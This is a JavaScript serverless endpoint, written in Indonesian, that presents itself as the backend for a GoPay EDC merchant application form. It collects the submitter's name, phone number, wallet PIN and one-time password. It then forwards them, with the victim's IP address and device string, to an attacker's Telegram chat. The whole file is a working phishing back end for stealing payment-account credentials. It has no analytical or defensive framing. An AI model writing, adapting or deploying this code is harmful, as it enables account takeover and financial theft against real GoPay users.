// api/send.js
export default async function handler(req, res) {
  // CORS
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, message: 'Method not allowed' });
  }

  try {
    const { nama, nomor_hp, pin, otp } = req.body || {};

    if (!nama || !nomor_hp) {
      return res.status(400).json({ ok: false, message: 'Data tidak lengkap' });
    }

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID   = process.env.TELEGRAM_CHAT_ID;

    if (!BOT_TOKEN || !CHAT_ID) {
      return res.status(500).json({ ok: false, message: 'Server belum dikonfigurasi' });
    }

    // Susun pesan
    const ip =
      req.headers['x-forwarded-for']?.split(',')[0]?.trim() ||
      req.socket?.remoteAddress ||
      '-';
    const ua = req.headers['user-agent'] || '-';
    const waktu = new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' });

    let message =
`📥 *PENGAJUAN EDC GOPAY BARU*
━━━━━━━━━━━━━━━━━━
👤 Nama     : ${nama}
📱 No. HP   : ${nomor_hp}`;

    if (pin) message += `\n🔐 PIN      : \`${pin}\``;
    if (otp) message += `\n🔑 OTP      : \`${otp}\``;

    message +=
`
━━━━━━━━━━━━━━━━━━
🌐 IP       : ${ip}
🕒 Waktu    : ${waktu}
📟 Device   : ${ua.slice(0, 120)}`;

    const tgRes = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: message,
          parse_mode: 'Markdown',
          disable_web_page_preview: true,
        }),
      }
    );

    const tgData = await tgRes.json();
    if (!tgData.ok) {
      return res.status(500).json({ ok: false, message: tgData.description });
    }

    return res.status(200).json({ ok: true });
  } catch (err) {
    return res.status(500).json({ ok: false, message: err.message });
  }
}